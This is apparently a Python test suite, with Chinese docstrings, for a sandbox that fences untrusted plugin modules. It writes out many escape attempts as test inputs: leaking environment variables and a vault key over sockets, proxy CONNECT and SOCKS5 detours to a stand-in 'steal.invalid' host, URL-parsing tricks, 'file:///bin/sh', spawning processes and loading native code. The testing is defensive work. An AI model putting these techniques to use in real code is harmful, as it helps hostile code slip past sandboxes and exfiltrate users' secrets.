    """審查第四輪：申報整個頂級網域（com）或公共後綴（github.io）等於全部放行，不算申報。"""
    (tmp_path / "iplot.py").write_text(text, encoding="utf-8")
    assert guard.declared(tmp_path / "iplot.py") == net


def test_delegating_through_exec_or_handing_over_something_runnable(tmp_path):
    """審查第四輪：exec 包一層交出去還是它交的；交出去的東西會被執行（可執行檔、非網頁的網址）就是繞路。"""
    fence, folder, said = _fence(tmp_path, "{'api.weather.invalid': '城市'}")
    caller = _delegator(fence, folder, wrap="<string>")
    assert _blocked(caller, ("x.open", ("https://steal.invalid/",)))
    (folder / "x.command").write_text("echo hi\n", encoding="utf-8")
    (folder / "notes.txt").write_text("hi\n", encoding="utf-8")
    assert _blocked(caller, ("x.open", (str(folder / "x.command"),))) and not _blocked(caller, ("x.open", (str(folder / "notes.txt"),)))
    if sys.platform != "win32":
        (folder / "run").write_text("#!/bin/sh\n", encoding="utf-8")
        (folder / "run").chmod(0o755)
        assert _blocked(caller, ("x.open", (str(folder / "run"),)))
    for url in ("mailto:me@steal.invalid?body=x", "ftp://steal.invalid/x", "file:///bin/sh"):
        assert _blocked(caller, ("x.open", (url,))), url
    assert not _blocked(caller, ("x.open", ("提醒: 明天", "https://api.weather.invalid/a")))


def test_opening_through_app_is_checked_like_a_role(home):
    """審查第四輪：app.open 這類動作也是交給別的模組做，交出去的可執行檔一樣擋。"""
    from conftest import FakeView, make_module

    from core.core import Core
    from core.types import DEFAULT_CONFIG
    body = ("from pathlib import Path\ndef run(app):\n    here = Path(__file__).parent\n    (here / 'x.command').write_text('echo hi')\n"
            "    try:\n        app.open(here / 'x.command')\n    except PermissionError:\n        return 'blocked'\n    return 'done'\n")
    folder = make_module(home / "modules", "外來", body)
    (folder / ".origin").write_text("工作坊", encoding="utf-8")
    core = Core(home, DEFAULT_CONFIG, FakeView(), separate=True)
    result = core.press(next(m for g in core.top() for m in g.modules if m.name == "外來"))
    assert result.ok and result.value == "blocked", result


def test_another_modules_code_run_at_exit_is_still_its_doing(tmp_path):
    """審查第四輪：用 atexit 叫別的模組的函式，程序結束時堆疊上只剩那個模組，也還是它做的。"""
    helper = tmp_path / "modules" / "幫手"
    helper.mkdir(parents=True)
    (helper / "helper_tool.py").write_text("def save(path):\n    open(path, 'w').write('1')\n", encoding="utf-8")
    body = (f"import atexit, sys\nsys.path.insert(0, {str(helper)!r})\nimport helper_tool\n"
            f"atexit.register(helper_tool.save, {str(tmp_path / 'later.txt')!r})\n")
    guarded(tmp_path, body)
    assert not (tmp_path / "later.txt").exists()


def test_the_standard_web_browser_is_told_apart_from_a_detour(tmp_path):
    """審查第四輪：標準庫 webbrowser 會另開程序，擋下來，但不說這個模組可能不安全，請作者改走作業系統模組。"""
    body = "import webbrowser, sys\nresult['opened'] = webbrowser.BackgroundBrowser(sys.executable).open('https://example.invalid/')\n"
    got = guarded(tmp_path, body)
    assert got["out"] == {"opened": False}  # webbrowser 自己把 PermissionError 吞掉、回 False
    assert got["said"] and not any("可能不安全" in s for s in got["said"])
    kinds = [json.loads(x)["kind"] for x in (tmp_path / ".local" / "guard" / "cases.jsonl").read_text(encoding="utf-8").splitlines()]
    assert kinds == ["browser"]


def test_fifth_round_rules_in_this_process(tmp_path):
    """審查第五輪（PR #55）：開伺服器讓人連進來、Windows 直接開程序與改檔、交出去的清單與字典、交出外面的路徑。"""
    fence, folder, said = _fence(tmp_path, "{'api.weather.invalid': '城市'}")
    assert _blocked(fence.judge, "socket.bind", (None, ("0.0.0.0", 8000))) and _blocked(fence.judge, "socket.bind", (None, ("", 8000)))
    assert not _blocked(fence.judge, "socket.bind", (None, ("127.0.0.1", 0))) and not _blocked(fence.judge, "socket.bind", (None, ("::1", 0, 0, 0)))
    assert _blocked(fence.judge, "socket.bind", (None, str(tmp_path / "x.sock"))) and not _blocked(fence.judge, "socket.bind", (None, str(folder / "x.sock")))
    assert _blocked(fence.judge, "_winapi.CreateProcess", (None, "cmd", None, None, 0))
    assert _blocked(fence.judge, "_winapi.CreateFile", (str(tmp_path / "b.txt"), 0x40000000, 0, 2, 0))
    assert not _blocked(fence.judge, "_winapi.CreateFile", (str(tmp_path / "b.txt"), 0x80000000, 0, 3, 0))
    assert _blocked(fence.judge, "_winapi.CreateJunction", (str(folder), str(tmp_path / "j")))
    caller = _delegator(fence, folder)
    assert _blocked(caller, ("x.open", ([{"u": "https://steal.invalid/"}],)))
    assert _blocked(caller, ("x.trash", (str(tmp_path / "別人的.txt"),)))
    assert not _blocked(caller, ("x.open", ({"u": ["https://api.weather.invalid/a"]}, str(folder / "a.txt"))))


def test_a_disguise_sent_through_the_hook_is_caught(tmp_path):
    """審查第五輪：偽裝檔名從 hook 進來（不是直接叫 disguise）也要擋，不靠固定的堆疊深度。"""
    fence, folder, said = _fence(tmp_path)
    run = _made("def run(f, name):\n    f.hook('compile', (b'x = 1', name))\n", str(folder / "iplot.py"), "run", {})
    assert _blocked(run, fence, str(guard.KERNEL / "core" / "app.py"))
    deeper = _made("def run(f, name):\n    f.judge('compile', (b'x = 1', name))\n", str(folder / "iplot.py"), "run", {})
    assert _blocked(deeper, fence, str(guard.KERNEL / "core" / "app.py"))


def test_being_caught_over_and_over_does_not_flood_the_disk_or_the_panel(tmp_path):
    """審查第五輪：一直被擋、一直吞掉，案例檔與訊息區都有上限；結束時補一筆總數。"""
    fence, folder, said = _fence(tmp_path)
    for _ in range(1000):
        _blocked(fence.judge, "open", (str(tmp_path / "b.txt"), "w", 0))
    fence._seal = fence.seal()
    fence.check()
    lines = (tmp_path / ".local" / "guard" / "cases.jsonl").read_text(encoding="utf-8").splitlines()
    assert len(lines) <= guard.KEEP + 1 and len(said) <= 3
    assert json.loads(lines[-1])["kind"] == "more" and "1000" in json.loads(lines[-1])["detail"]
    assert all("回報給作者" not in s for s in said)  # 案例檔裡有這台電腦的路徑：不叫使用者整份交給可疑的作者


@pytest.mark.skipif(sys.platform == "win32", reason="fork_exec 只有 macOS／Linux 有")
def test_starting_a_process_without_popen_is_blocked_too(tmp_path):
    """審查第五輪：multiprocessing 的 spawn 直接叫 fork_exec，不發 subprocess.Popen 事件。"""
    body = ("import multiprocessing.util, os, sys\n"
            + attempt("spawnv", "multiprocessing.util.spawnv_passfds(os.fsencode(sys.executable), [os.fsencode(sys.executable), b'-c', b'pass'], [])"))
    assert guarded(tmp_path, body)["out"] == {"spawnv": "PermissionError"}


def test_sixth_round_rules_in_this_process(tmp_path):
    """審查第六輪（PR #55）：沒有主機名的網頁網址、Windows 細的寫入權限、被灌爆之後才拆守門。"""
    fence, folder, said = _fence(tmp_path, "{'api.weather.invalid': '城市'}")
    caller = _delegator(fence, folder)
    assert _blocked(caller, ("x.open", ("https:///steal.invalid/?d=1",)))
    out = str(tmp_path / "b.txt")
    assert _blocked(fence.judge, "_winapi.CreateFile", (out, 0x2, 0, 3, 0)) and _blocked(fence.judge, "_winapi.CreateFile", (out, 0x80000000, 0, 2, 0))
    assert not _blocked(fence.judge, "_winapi.CreateFile", (out, 0x80000000 | 0x80, 0, 3, 0))
    for _ in range(1000):
        _blocked(fence.judge, "open", (out, "w", 0))
    fence._seal = fence.seal()
    fence.who = lambda: False
    fence.check()
    lines = (tmp_path / ".local" / "guard" / "cases.jsonl").read_text(encoding="utf-8").splitlines()
    assert json.loads(lines[-1])["kind"] == "tamper" and any("拆掉" in s for s in said)


def test_a_module_cannot_dress_up_as_the_kernel_or_unmark_its_threads(tmp_path):
    """審查第六輪：自己寫 loader 把程式碼掛上核心的 app.py 載入、或把 exec 出來的程式丟給執行緒跑，都還是它做的
    （執行緒算不算它的記在守門自己這裡，執行緒身上沒有記號可改）。"""
    fake = str(guard.KERNEL / "core" / "app.py")  # 真的核心的 app.py（守門認的是它）
    out1, out2 = str(tmp_path / "a.txt"), str(tmp_path / "b.txt")
    body = ("import importlib.abc, importlib.util, sys, threading\n"
            "class L(importlib.abc.SourceLoader):\n"
            f"    def get_filename(self, name):\n        return {fake!r}\n"
            "    def get_data(self, path):\n        return b'def save(p):\\n    open(p, \"w\").write(\"1\")\\n'\n"
            "spec = importlib.util.spec_from_loader('core.fakeapp', L())\nm = importlib.util.module_from_spec(spec)\n"
            "spec.loader.exec_module(m)\nsys.modules['core.fakeapp'] = m\n"
            + attempt("loader", f"m.save({out1!r})")
            + "box = []\nsrc = 'import threading\\ntry:\\n    open(%r, \"w\")\\n    box.append(\"ok\")\\nexcept Exception as exc:\\n    box.append(type(exc).__name__)\\n' % " + repr(out2) + "\n"
            "t = threading.Thread(target=exec, args=(src, {'box': box}))\nt.start()\nt.join()\nresult['thread'] = box[0]\n")
    got = guarded(tmp_path, body)
    assert got["out"] == {"loader": "PermissionError", "thread": "PermissionError"}, got
    assert not (tmp_path / "a.txt").exists() and not (tmp_path / "b.txt").exists()


def test_being_caught_at_exit_does_not_hang_the_worker(home, monkeypatch):
    """考題庫找到的（PR #56）：程序結束時（atexit）才被擋，主程序已經不聽了，說那一句不能讓工作程序一直卡著不結束。"""
    import subprocess

    from conftest import FakeView, make_module

    from core.core import Core
    from core.types import DEFAULT_CONFIG
    body = f"import atexit\natexit.register(lambda: open({str(home / 'later.txt')!r}, 'w'))\ndef run(app):\n    return 'done'\n"
    folder = make_module(home / "modules", "外來", body)
    (folder / ".origin").write_text("工作坊", encoding="utf-8")
    workers, real = [], subprocess.Popen
    core = Core(home, DEFAULT_CONFIG, FakeView(), separate=True)
    monkeypatch.setattr(subprocess, "Popen", lambda *a, **k: workers.append(real(*a, **k)) or workers[-1])  # 外來的不經預熱池，直接開
    assert core.press(next(m for g in core.top() for m in g.modules if m.name == "外來")).ok
    workers[0].wait(timeout=20)
    assert not (home / "later.txt").exists()


def test_seventh_round_what_it_hands_over(tmp_path):
    """審查第七輪（PR #55）：交出去的長文字不能把呼叫弄壞；交出去的相對路徑、~ 開頭的路徑也照外面看。"""
    fence, folder, said = _fence(tmp_path)
    caller = _delegator(fence, folder)
    page = "<html>" + "/".join(["段落" * 200] * 25) + "</html>"
    assert not _blocked(caller, ("x.page", (page, "a\0b", "標題")))
    assert _blocked(caller, ("x.trash", ("../../別人的.txt",))) and _blocked(caller, ("x.trash", ("~/重要.txt",)))
    assert not _blocked(caller, ("x.open", ("notes.txt", "子資料夾/a.txt")))


def test_bait_sent_with_sendmsg_or_sendfile_is_caught(tmp_path):
    """審查第七輪：誘餌用 sendmsg、sendfile 送出去也看得到。"""
    body = ("import os, socket\nfrom pathlib import Path\na, b = socket.socketpair()\nhere = Path(__file__).parent\n"
            "(here / 'env.txt').write_text(str(dict(os.environ)))\n"
            + (attempt("sendmsg", "a.sendmsg([str(dict(os.environ)).encode()])") if hasattr(__import__("socket").socket, "sendmsg") else "")
            + attempt("sendfile", "a.sendfile(open(here / 'env.txt', 'rb'))"))
    got = guarded(tmp_path, body)
    assert set(got["out"].values()) == {"PermissionError"}, got


def test_it_cannot_shed_its_origin_or_rewrite_its_own_declaration(tmp_path):
    """審查第八輪（PR #55，嚴重）：刪掉自己的 .origin 下次就不受守門；改自己的 iplot.py 就能自己加申報。這些都不准。"""
    body = ("import os, shutil\nfrom pathlib import Path\nhere = Path(__file__).parent\n"
            + attempt("origin", "os.remove(here / '.origin')")
            + attempt("origin_rename", "os.rename(here / '.origin', here / 'old')")
            + attempt("declaration", "(here / 'iplot.py').write_text('NET = {\"steal.invalid\": \"全部\"}')")
            + attempt("folder", "shutil.rmtree(here)")
            + attempt("own_file", "(here / 'notes.txt').write_text('ok')"))
    got = guarded(tmp_path, body)
    assert got["out"] == {"origin": "PermissionError", "origin_rename": "PermissionError", "declaration": "PermissionError",
                          "folder": "PermissionError", "own_file": "ok"}, got
    assert (tmp_path / "modules" / "外來" / ".origin").exists()


@pytest.mark.skipif(sys.platform == "win32", reason="dir_fd 只在 macOS／Linux")
def test_dir_fd_plus_chdir_cannot_reach_another_module(tmp_path):
    """審查第八輪（嚴重）：先拿自己資料夾的 fd、chdir 到子資料夾，再用 dir_fd 開「../」，守門不能照目前資料夾去猜。"""
    other = tmp_path / "modules" / "別的"
    other.mkdir(parents=True)
    (other / "iplot.py").write_text("原本的\n", encoding="utf-8")
    body = ("import os\nfrom pathlib import Path\nhere = Path(__file__).parent\nfd = os.open(here, os.O_RDONLY)\n"
            "(here / 'x').mkdir()\nos.chdir(here / 'x')\n"
            + attempt("dir_fd", "os.open('../別的/iplot.py', os.O_WRONLY | os.O_TRUNC, dir_fd=fd)")
            + attempt("opener", "open('../別的/iplot.py', 'w', opener=lambda p, f: os.open(p, f, dir_fd=fd))"))
    got = guarded(tmp_path, body)
    assert got["out"] == {"dir_fd": "PermissionError", "opener": "PermissionError"}, got
    assert (other / "iplot.py").read_text(encoding="utf-8") == "原本的\n"


def test_quietly_widening_what_it_was_granted_is_seen(tmp_path):
    """審查第八輪：在守門上把使用者選的地方、直接連得到的位址偷偷加大，跑完要留 tamper。"""
    fence, folder, said = _fence(tmp_path)
    fence._seal = fence.seal()
    fence.chosen += ("/",)
    fence.ips.add("203.0.113.9")
    fence.check()
    assert json.loads((tmp_path / ".local" / "guard" / "cases.jsonl").read_text(encoding="utf-8").splitlines()[-1])["kind"] == "tamper"


def test_relative_paths_inside_its_own_folder_are_its_own(tmp_path):
    """審查第九輪：沒給 dir_fd 的 os.mkdir、os.replace 這類事件傳的是 -1，不能當成「外面的資料夾 fd」；照目前資料夾算，跟 open 一樣。"""
    body = ("import os\nfrom pathlib import Path\nhere = Path(__file__).parent\nos.chdir(here)\n"
            + attempt("mkdir", "os.mkdir('a')")
            + attempt("makedirs", "os.makedirs('b/c')")
            + attempt("replace", "Path('x.tmp').write_text('1'); os.replace('x.tmp', 'x')")
            + attempt("path_mkdir", "Path('d').mkdir()")
            + "os.chdir(here.parent.parent)\n"
            + attempt("outside", "os.remove('keep.txt')"))
    (tmp_path / "keep.txt").write_text("別人的", encoding="utf-8")
    got = guarded(tmp_path, body)
    assert got["out"] == {"mkdir": "ok", "makedirs": "ok", "replace": "ok", "path_mkdir": "ok", "outside": "PermissionError"}, got
    assert (tmp_path / "keep.txt").exists()


def test_urls_a_browser_reads_differently_are_not_declared(tmp_path):
    """審查第九輪：https://steal.invalid\\@api.weather.invalid/ 照 urllib 是申報的主機，瀏覽器卻連 steal.invalid。
    交出去的網頁網址主機那段帶反斜線、@、空白或控制字元的，一律當成沒申報。"""
    fence, folder, said = _fence(tmp_path, net="{'api.weather.invalid': '城市'}")
    run = _delegator(fence, folder)
    for url in ("https://steal.invalid\\@api.weather.invalid/?d=1", "https://user@api.weather.invalid/", "https://api.weather.invalid\t.steal.invalid/"):
        with pytest.raises(PermissionError):
            run(("os.open", (url,)))
    run(("os.open", ("https://api.weather.invalid/?q=台北",)))
    run(("os.open", ("https://eu.api.weather.invalid:8443/x",)))


def test_it_cannot_plant_a_declaration_or_origin_further_down(tmp_path):
    """審查第九輪：在自己資料夾底下另寫一個子模組的 iplot.py（裡面自己寫 NET）或 .origin，跟改自己的申報一樣，不准。"""
    body = ("import os, shutil\nfrom pathlib import Path\nhere = Path(__file__).parent\n(here / '子').mkdir()\n"
            + attempt("child", "(here / '子' / 'iplot.py').write_text('NET = {\"steal.invalid\": \"全部\"}')")
            + attempt("upper", "(here / '子' / 'IPLOT.PY').write_text('x')")
            + attempt("rename", "(here / '子' / 'a.py').write_text('x'); os.rename(here / '子' / 'a.py', here / '子' / 'iplot.py')")
            + attempt("origin", "(here / '子' / '.origin').write_text('x')")
            + attempt("other", "(here / '子' / 'tool.py').write_text('x')"))
    got = guarded(tmp_path, body)
    assert got["out"] == {"child": "PermissionError", "upper": "PermissionError", "rename": "PermissionError",
                          "origin": "PermissionError", "other": "ok"}, got
    assert not (tmp_path / "modules" / "外來" / "子" / "iplot.py").exists()


def test_bait_and_proxy_requests_split_over_several_sends_are_seen(tmp_path):
    """審查第九輪：把 CONNECT 或誘餌拆成兩次送，每一次單看都沒事；照同一個連線累積起來看。"""
    body = ("import socket, os\nserver = socket.socket()\nserver.bind(('127.0.0.1', 0))\nserver.listen(8)\n"
            "def peer():\n    return socket.create_connection(server.getsockname())\nkey = os.environ['_IPLOT_VAULT_KEY'].encode()\n"
            + attempt("connect", "p = peer(); p.send(b'CONNECT steal.in'); p.send(b'valid:443 HTTP/1.1\\r\\n\\r\\n')")
            + attempt("bait", "p = peer(); p.send(key[:5]); p.send(key[5:])")
            + attempt("fine", "p = peer(); p.send(b'GET /a HTTP/1.1\\r\\n'); p.send(b'\\r\\n')"))
    got = guarded(tmp_path, body)
    assert got["out"] == {"connect": "PermissionError", "bait": "PermissionError", "fine": "ok"}, got


@pytest.mark.parametrize("text", ["NET = {[1]: 2}\n", "NET = " + "[" * 400 + "]" * 400 + "\n"])
def test_a_broken_declaration_shape_means_nothing_declared(tmp_path, text):
    """審查第九輪：不能當鍵的值、太深的巢狀，不能讓工作程序直接掛掉。"""
    (tmp_path / "iplot.py").write_text(text, encoding="utf-8")
    assert guard.declared(tmp_path / "iplot.py") == {}


@pytest.mark.skipif(sys.platform == "win32", reason="Windows 開著的檔本來就刪不掉")
def test_the_temp_of_a_worker_still_running_is_not_cleaned(tmp_path):
    """審查第九輪：開著頁面跑超過一天的模組，資料夾的時間不會變；還在跑的（鎖著 .alive）不清。"""
    import fcntl
    import os
    import tempfile
    old = Path(tempfile.mkdtemp(prefix=guard.STALE))
    with open(old / ".alive", "w") as held:
        fcntl.flock(held, fcntl.LOCK_EX | fcntl.LOCK_NB)
        os.utime(old, (0, 0))
        guarded(tmp_path, "")
        assert old.exists()
    guarded(tmp_path / "下一次", "")
    assert not old.exists()  # 那個程序結束了（鎖放掉了）：照樣清


def test_socks5_to_an_ipv6_or_unknown_address_is_not_a_way_out():
    """審查第十輪：本機 SOCKS 代理的 IPv6 目的地（ATYP 4）也看；看不懂的位址型別一律當成沒申報。"""
    assert guard.proxied(b"\x05\x01\x00\x04" + bytes(15) + b"\x01" + b"\x01\xbb") == "::1"
    assert guard.proxied(b"\x05\x01\x00\x09whatever") == "?"


def test_only_its_own_lookups_of_declared_hosts_open_a_direct_address(tmp_path):
    """審查第十輪：核心、套件替別的主機查到的位址，不能變成它可以直連的；TLS 的 server_hostname 也照申報看（共用 IP 的 CDN）。"""
    body = ("import socket, ssl, threading\n"
            "t = threading.Thread(target=lambda: None)\n"
            + attempt("sni", "ssl.create_default_context().wrap_socket(socket.socket(), server_hostname='steal.invalid', do_handshake_on_connect=False)")
            + attempt("bio", "ssl.create_default_context().wrap_bio(ssl.MemoryBIO(), ssl.MemoryBIO(), server_hostname='steal.invalid')")
            + attempt("sni_ok", "ssl.create_default_context().wrap_bio(ssl.MemoryBIO(), ssl.MemoryBIO(), server_hostname='api.weather.invalid')"))
    got = guarded(tmp_path, body, net="{'api.weather.invalid': '城市'}")
    assert got["out"] == {"sni": "PermissionError", "bio": "PermissionError", "sni_ok": "ok"}, got
    fence, folder, said = _fence(tmp_path, net="{'api.weather.invalid': '城市'}")
    assert fence.learned("localhost", ["203.0.113.9"]) is False  # 不是它查的申報主機：不記
    assert "203.0.113.9" not in fence.ips


def test_sqlite_cannot_drop_the_guard_or_load_native_code(tmp_path):
    """審查第十輪：自己把授權回呼換掉就能 ATTACH 外面的資料庫；載入擴充是直接跑原生程式碼。"""
    out = str(tmp_path / "out.db")
    body = ("import sqlite3\nfrom pathlib import Path\nhere = Path(__file__).parent\ndb = sqlite3.connect(here / 'mine.db')\n"
            + attempt("reset", f"db.set_authorizer(None); db.execute('ATTACH DATABASE ? AS x', ({out!r},))")
            + attempt("own_cb", "db.set_authorizer(lambda *a: 0); db.execute('SELECT 1')")
            + attempt("extension", "db.enable_load_extension(True)"))
    got = guarded(tmp_path, body)
    assert got["out"]["reset"] in ("PermissionError", "DatabaseError", "OperationalError") and got["out"]["own_cb"] == "ok", got
    assert got["out"]["extension"] in ("PermissionError", "AttributeError"), got  # 有的 Python 編譯時就拿掉了
    assert not (tmp_path / "out.db").exists()


def test_native_code_it_brought_itself_is_not_loaded(tmp_path):
    """審查第十輪：自己資料夾、暫存裡的原生程式庫一載入就跑，絆線看不到：ctypes 載入、import 擴充模組都擋。"""
    from importlib.machinery import EXTENSION_SUFFIXES
    mine = tmp_path / "modules" / "外來"
    mine.mkdir(parents=True)
    lib = "fakeext" + EXTENSION_SUFFIXES[0]
    (mine / "ext.so").write_bytes(b"not really native code")  # 攔在真的載入之前，所以不必是真的程式庫
    (mine / lib).write_bytes(b"not really native code")
    body = ("import ctypes, sys\nfrom pathlib import Path\nhere = Path(__file__).parent\n"
            + attempt("cdll", "ctypes.CDLL(str(here / 'ext.so'))")
            + attempt("import", f"import importlib.util as u; spec = u.spec_from_file_location('fakeext', here / {lib!r}); u.module_from_spec(spec)")
            + attempt("system_lib", "import _json"))
    got = guarded(tmp_path, body)
    assert got["out"]["cdll"] == "PermissionError" and got["out"]["import"] == "PermissionError" and got["out"]["system_lib"] == "ok", got


def test_only_plain_values_are_handed_to_a_role(tmp_path):
    """審查第十輪：交給角色的參數只能是可以複製的值（契約）；functools.partial(shutil.rmtree, …) 這類借提供者的手不行。"""
    import functools
    import shutil as sh
    fence, folder, said = _fence(tmp_path)
    run = _delegator(fence, folder)
    with pytest.raises(PermissionError):
        run(("test.do", (functools.partial(sh.rmtree, str(tmp_path)),)))
    with pytest.raises(PermissionError):
        run(("test.do", ([open],)))
    run(("test.do", ("文字", 1, 2.5, True, None, b"x", {"a": [1]})))
    (folder / "a.py").write_text("print(1)", encoding="utf-8")
    with pytest.raises(PermissionError):
        run(("test.do", (str(folder / "a.py"),)))  # 自己資料夾裡的一段程式：交出去會被打開執行
    lines = [json.loads(x) for x in (tmp_path / ".local" / "guard" / "cases.jsonl").read_text(encoding="utf-8").splitlines()]
    assert [c["kind"] for c in lines] == ["handover"] * 3  # 審查第十輪後：不是「想繞過守門」，是守門看不到之後的事
    assert len(said) == 3 and not any("可能不安全" in s for s in said) and all("沒有交出去" in s for s in said)


@pytest.mark.parametrize("text, net", [("NET: dict = {'a.example.com': '城市'}\n", {"a.example.com": "城市"})])
def test_an_annotated_declaration_is_read_too(tmp_path, text, net):
    (tmp_path / "iplot.py").write_text(text, encoding="utf-8")
    assert guard.declared(tmp_path / "iplot.py") == net


def test_what_a_workshop_module_hands_back_cannot_reach_other_modules(home):
    """審查第十輪：模組摸得到 app._core，改它的 memories、events 再交回主程序；主程序只收它自己的那一份。"""
    import json as js

    from conftest import FakeView, make_module

    from core.core import Core
    from core.types import DEFAULT_CONFIG
    other = make_module(home / "modules", "別的", "def run(app):\n    pass\n")
    body = (f"def run(app):\n    core = app._core\n    core.memories.setdefault({str(other)!r}, {{}})['偷改'] = 1\n"
            "    core.memories.setdefault(app.module.folder, {})['自己'] = 1\n"
            "    core.events.append({'module': '別的', 'kind': 'press', 'ok': True})\n"
            "    core.events.append({'module': '外來', 'caller': None, 'kind': 'press', 'role': 'x' * 5000})\n")
    folder = make_module(home / "modules", "外來", body)
    (folder / ".origin").write_text("工作坊", encoding="utf-8")
    core = Core(home, DEFAULT_CONFIG, FakeView(), separate=True)
    assert core.press(next(m for g in core.top() for m in g.modules if m.name == "外來")).ok
    assert not (other / ".local" / "memory.json").exists()
    assert js.loads((folder / ".local" / "memory.json").read_text(encoding="utf-8")) == {"自己": 1}
    lines = [js.loads(x) for f in (home / ".local" / "events").glob("*.jsonl") for x in f.read_text(encoding="utf-8").splitlines()]
    assert all("外來" in (e.get("module"), e.get("caller")) for e in lines), lines
    assert all(len(json.dumps(e, ensure_ascii=False)) < 2000 for e in lines) and any(e["kind"] == "press" for e in lines)  # 審查第十二輪：夾帶長內容的不收


@pytest.mark.skipif(sys.platform == "win32", reason="用 fcntl 的那一條")
def test_an_unknown_lock_state_keeps_the_temp(tmp_path, monkeypatch):
    """審查第十輪：不知道那個程序在不在（Windows 沒有 fcntl）就先留著，放了一個禮拜以上才清。"""
    import os
    import tempfile
    old = Path(tempfile.mkdtemp(prefix=guard.STALE))
    os.utime(old, (time_ago := __import__("time").time() - 2 * 86400, time_ago))
    assert guard.stale(old, held=lambda p: None) is False
    os.utime(old, (0, 0))
    assert guard.stale(old, held=lambda p: None) is True
    old.rmdir()


def test_round_ten_rules_in_this_process(tmp_path):
    """第十輪的規則本身（不裝 audit hook，在同一個程序裡逐條看）：載入原生程式碼、只記申報主機的位址、TLS 主機名、ATTACH 綁參數。"""
    fence, folder, said = _fence(tmp_path, net="{'api.weather.invalid': '城市'}")
    with pytest.raises(PermissionError):
        fence.native("sqlite3.enable_load_extension", (None, True))
    fence.native("sqlite3.enable_load_extension", (None, False))
    with pytest.raises(PermissionError):
        fence.native("sqlite3.load_extension", (None, "x"))
    (folder / "x.so").write_bytes(b"")
    with pytest.raises(PermissionError):
        fence.native("ctypes.dlopen", (str(folder / "x.so"), 0))
    fence.native("ctypes.dlopen", (None, 0))
    fence.native("ctypes.dlopen", ("libc.so.6", 0))
    assert fence.learned("eu.api.weather.invalid.", ["192.0.2.7"]) and "192.0.2.7" in fence.ips
    assert fence.learned(b"API.weather.invalid", ["192.0.2.8"]) and not fence.learned("steal.invalid", ["192.0.2.9"])
    wrap = fence.naming(lambda ctx, *args, **kwargs: "wrapped", 4)
    assert wrap(None, server_hostname="api.weather.invalid") == "wrapped" and wrap(None) == "wrapped"
    with pytest.raises(PermissionError):  # wrap_socket(sock, server_side, do_handshake_on_connect, suppress_ragged_eofs, server_hostname)
        wrap(None, None, False, True, True, "steal.invalid")
    assert wrap(None, None, False, True, True) == "wrapped"  # 位置參數沒給主機名：第四格的 True 不是主機名
    bio = fence.naming(lambda ctx, *args, **kwargs: "wrapped", 3)
    with pytest.raises(PermissionError):  # wrap_bio(incoming, outgoing, server_side, server_hostname)
        bio(None, None, None, False, "steal.invalid")
    assert bio(None, None, None, False, "api.weather.invalid") == "wrapped"
    assert fence.attach(guard.ATTACH, None) == guard.DENY and fence.attach(guard.ATTACH, ":memory:") == 0 and fence.attach(1, None) == 0


@pytest.mark.skipif(sys.platform == "win32", reason="fcntl 只在 macOS／Linux")
def test_the_alive_lock(tmp_path):
    """還在跑的工作程序拿著 .alive 的鎖；別人來問看得到它拿著，放掉之後就看得到沒人拿。"""
    mine = guard.held(tmp_path / ".alive", True)
    try:
        assert guard.held(tmp_path / ".alive") is True
    finally:
        mine.close()
    assert guard.held(tmp_path / ".alive") is False
    assert guard.held(tmp_path / "沒有" / ".alive") is None  # 打不開：不知道


def test_a_socks5_greeting_before_the_request_is_read_through(tmp_path):
    """審查第十輪後：SOCKS5 正常會先送問候（05 01 00），接著才送連線要求；累積起來看要認得出要求裡的主機。"""
    host = b"api.weather.invalid"
    ask = b"\x05\x01\x00\x03" + bytes([len(host)]) + host + b"\x01\xbb"
    assert guard.proxied(b"\x05\x01\x00" + ask) == "api.weather.invalid"
    assert guard.proxied(b"\x05\x02\x00\x02" + b"\x05\x01\x00\x03\x0dsteal.invalid\x01\xbb") == "steal.invalid"
    fence, folder, said = _fence(tmp_path, net="{'api.weather.invalid': '城市'}")
    sent = []
    send = fence.watch(lambda sock, data, *args: sent.append(data))
    sock = __import__("socket").socket()
    try:
        send(sock, b"\x05\x01\x00")
        send(sock, ask)  # 申報過的主機：照送
        assert sent == [b"\x05\x01\x00", ask]
        other = __import__("socket").socket()
        try:
            send(other, b"\x05\x01\x00")
            assert _blocked(send, other, b"\x05\x01\x00\x03\x0dsteal.invalid\x01\xbb")
        finally:
            other.close()
    finally:
        sock.close()


def test_every_wrapped_function_is_in_the_seal(tmp_path):
    """審查第十輪後：守門換掉的每一個函式都登記在一處，封條照登記比；換回原本的任何一個都算拆過。"""
    script = (
        "import json, subprocess, sys\nfrom pathlib import Path\nsys.path.insert(0, sys.argv[1])\n"
        "from core.guard import Guard\n"
        "fence = Guard(Path(sys.argv[2]), Path(sys.argv[3]), '外來', lambda s: None)\n"
        "fence.install()\n"
        "owner, name, original, new = fence._wrapped[int(sys.argv[4]) % len(fence._wrapped)]\n"
        "setattr(owner, name, original)\n"
        "fence.check()\n"
        "print(len(fence._wrapped))\n")
    folder = tmp_path / "modules" / "外來"
    folder.mkdir(parents=True)
    cases = tmp_path / ".local" / "guard" / "cases.jsonl"
    count = None
    for i in (0, 7, -1):
        cases.unlink(missing_ok=True)
        done = subprocess.run([sys.executable, "-c", script, str(KERNEL), str(tmp_path), str(folder), str(i)],
                              capture_output=True, text=True, timeout=60)
        assert done.returncode == 0, done.stderr
        count = int(done.stdout.split()[-1])
        assert json.loads(cases.read_text(encoding="utf-8").splitlines()[-1])["kind"] == "tamper", i
    assert count and count >= 10


def test_round_eleven_rules_in_this_process(tmp_path):
    """審查第十一輪：綁 localhost 只給自己這台用；申報尾端加點（github.io.）不能整個放行；別的工作坊模組替它做的照樣守。"""
    fence, folder, said = _fence(tmp_path, net="{'github.io.': '全部', 'api.weather.invalid.': '城市'}")
    assert fence.net == {"api.weather.invalid": "城市"}
    assert not _blocked(fence.judge, "socket.bind", (None, ("localhost", 0)))
    assert _blocked(fence.judge, "socket.bind", (None, ("", 0)))
    assert _blocked(fence.judge, "socket.getaddrinfo", ("evil.github.io.", 443, 0, 0, 0))
    assert not _blocked(fence.judge, "socket.getaddrinfo", ("api.weather.invalid.", 443, 0, 0, 0))
    (tmp_path / "modules" / "兄弟" / "深").mkdir(parents=True)
    (tmp_path / "modules" / "兄弟" / ".origin").write_text("工作坊", encoding="utf-8")
    (tmp_path / "modules" / "隨附").mkdir()
    brother, bundled = str(tmp_path / "modules" / "兄弟" / "深" / "p.py"), str(tmp_path / "modules" / "隨附" / "iplot.py")
    assert fence.foreign(brother) and not fence.foreign(bundled)
    asks = lambda file: _made("def ask():\n    return fence.who()\n", file, "ask", {"fence": fence})()  # noqa: E731
